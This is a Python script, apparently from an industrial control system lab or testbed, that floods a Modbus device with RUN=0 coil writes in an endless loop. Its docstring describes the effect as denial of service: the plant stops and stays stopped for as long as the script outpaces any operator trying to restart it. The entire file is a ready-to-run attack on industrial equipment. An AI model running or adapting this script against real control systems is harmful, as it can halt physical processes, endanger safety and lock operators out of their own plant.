#!/usr/bin/env python
"""Port of the original attacks/stop_all.py.

Floods RUN=0. A legitimate Coil write — needs no sensor spoofing, works
unchanged against the new backend. Effect: denial of service, the plant
halts and stays halted for as long as this script keeps writing faster
than an operator could write RUN=1 back.
"""

import argparse

from common import RUN, UNIT_ID, connect


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    args = parser.parse_args()

    client = connect(args.host, args.port)
    print(f"Flooding RUN=0 on {args.host}:{args.port} (Ctrl+C to stop)...")
    try:
        while True:
            client.write_coil(RUN, False, slave=UNIT_ID)
    except KeyboardInterrupt:
        pass
    finally:
        client.close()


if __name__ == "__main__":
    main()
